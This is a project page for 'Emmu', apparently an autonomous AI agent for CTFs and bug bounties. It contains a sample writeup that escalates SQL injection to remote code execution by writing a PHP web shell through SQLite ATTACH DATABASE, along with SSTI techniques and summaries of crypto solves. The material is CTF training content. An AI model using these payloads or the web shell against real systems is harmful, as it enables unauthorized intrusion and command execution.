# Automated Technical Writeups


*(Emmu got 20th place at [CyberSecurityChallenge.ie](https://ctf.cybersecuritychallenge.ie/users/1005) CTF Event).*

| | |
|---|---|
| <video width="100%" controls muted loop><source src="../../static/videos/emmu_ctf_manger_got_20th_position_at_CyberSecurityChallenge.ie_ctf_event.mp4" type="video/mp4">Your browser does not support the video tag.</video> | <video width="100%" controls muted loop><source src="../../static/videos/emmu_ctf_manger_doing_CyberSecurityChallenge.ie_ctf_event_PART_2_emmu_platform_section.webm" type="video/webm">Your browser does not support the video tag.</video> |


One of Emmu's core capabilities is generating professional, human-readable documentation of its own attacks. 
When a Bug Bounty pipeline completes or a CTF flag is captured, the `report_store.py` module compiles the raw session data into a finalized Markdown writeup.


## Example: Web Exploitation (SQLi to RCE)

### Challenge: "Corporate Directory"
**Category:** Web  
**Difficulty:** Medium  
**Flag:** `flag{un10n_b4s3d_rce_w1th_sqlite}`

### Executive Summary
The target application featured a searchable employee directory. By analyzing the search endpoint parameters, we discovered a Union-based SQL Injection vulnerability. Due to excessive database privileges, this was escalated to Remote Code Execution (RCE) by writing a malicious PHP payload to the web root.

### 1. Reconnaissance
The AI utilized `feroxbuster` (via generic MCP command) to discover the hidden `/admin/search.php` endpoint. 

Initial manual probing by the Web Specialist revealed that the `q=` parameter was vulnerable to SQL syntax errors when supplied with a single quote (`'`).

### 2. Exploitation (SQLi)
The AI drafted an exploitation plan and identified the backend as SQLite.
To determine the number of columns, the AI executed:
```sql
' ORDER BY 4--
```
(Failed - column 4 out of bounds)

```sql
' ORDER BY 3--
```
(Succeeded)

The AI then confirmed the injection via UNION:
```sql
' UNION SELECT 1,2,sqlite_version()--
```

### 3. Escalation to RCE
The Reviewer agent verified the SQLi and approved the escalation playbook. The AI leveraged the `ATTACH DATABASE` command to write a PHP web shell to the server's document root:

```sql
ATTACH DATABASE '/var/www/html/shell.php' AS shell; 
CREATE TABLE shell.pwn (dataz text); 
INSERT INTO shell.pwn (dataz) VALUES ('<?php system($_GET["cmd"]); ?>');--
```

### 4. Flag Capture
The AI accessed the dropped shell via the `fetch` MCP tool:
```bash
GET /shell.php?cmd=cat+/flag.txt
```

**Result:** `flag{un10n_b4s3d_rce_w1th_sqlite}`


## 🎛️ Emmu CTF Manager Showcase
---

<details>
<summary><strong>🔐 Crypto</strong> &nbsp;—&nbsp; <em>2 challenges</em></summary>
<br>

<table>
<tr>

### 🔓 Broken Cipher
**Difficulty:** `Medium`&nbsp; **Category:** `Crypto` **Porvider**: `AI GENRATED`

Emmu decodes a multi-layered cipher challenge involving base64 and ROT13 transformations, deriving the flag step by step without guessing.

**Techniques used:**
- Base64 decoding
- ROT13 cipher identification
- Multi-step flag reconstruction

</td>
</tr>
</table>

<br>

<table>
<tr>
<td align="center" width="460">
<video src="../../static/videos/emmu_solveing_meduim_crypto_challange.webm" controls width="440" height="250" style="border-radius:10px;object-fit:cover;"></video>
<img src="../../static/images/fef2da18-4601-4de2-9876-a845fc6331f4.png" width="440" style="border-radius:10px;border:1px solid #222;"/>
</td>
<td valign="top" width="360">

### 🧩 Square Pea
**Difficulty:** `Hard`&nbsp; **Category:** `Crypto` , **Porvider**: FlagYard 

Emmu breaks a non-standard RSA variant where the modulus is structured as \( n = p^2 q \), leveraging algebraic hints to recover prime factors and solve a discrete logarithm efficiently.

**Techniques used:**
- GCD-based factor recovery from crafted hints
- Exploiting modulus structure \( p^2 q \)
- Discrete logarithm reduction modulo \( p^2 \)
- Binomial expansion & lifting techniques (Paillier-style attack)

</td>
</tr>
</table>

</details>

---

<details>
<summary><strong>💥 Pwn</strong> &nbsp;—&nbsp; <em>coming soon</em></summary>
<br>
<p align="center"><em>Challenges will appear here as Emmu solves them.</em></p>
</details>

---

<details>
<summary><strong>🕵️ OSINT</strong> &nbsp;—&nbsp; <em>coming soon</em></summary>
<br>
<p align="center"><em>Challenges will appear here as Emmu solves them.</em></p>
</details>

---

<details>
<summary><strong>🔁 Reverse Engineering</strong> &nbsp;—&nbsp; <em>coming soon</em></summary>
<br>
<p align="center"><em>Challenges will appear here as Emmu solves them.</em></p>
</details>

---

<details>
<summary><strong>🌐 Web</strong> &nbsp;—&nbsp; <em>1 challenge</em></summary>
<br>

<table>
<tr>
<td align="center" width="460">
<img src="../../static/images/88eaa390-17b4-4b97-9f2d-e325854c7fb4.png" width="440" style="border-radius:10px;border:1px solid #222;"/>
<video src="../../static/videos/emmu_solve_squre_pea_crypto_challange_compreeed.webm" width="440" style="border-radius:10px;border:1px solid #222;" controls></video>
</td>
<td valign="top" width="360">

### 🧪 SSTI 1
**Difficulty:** `Easy`&nbsp; **Category:** `Web` **Provider:** `picoCTF`

Emmu exploits a Server-Side Template Injection (SSTI) vulnerability to achieve remote code execution and retrieve sensitive data from the server.

**Techniques used:**
- SSTI detection using `{{7*7}}`
- Python object introspection via `__subclasses__()`
- Identifying `os` execution primitives
- Command execution using `os.popen()`
- File system enumeration & flag extraction

**Result:**
- Successfully executed arbitrary commands on the server
- Retrieved flag from local environment

</td>
</tr>
</table>

<br>
</details>

---
> [!TIP]
> Emmu formats these reports automatically. You can access them via the Web Dashboard's "Reports" tab, where they can be exported directly to PDF or pushed to your personal Obsidian vault via the Discord C2 bot.
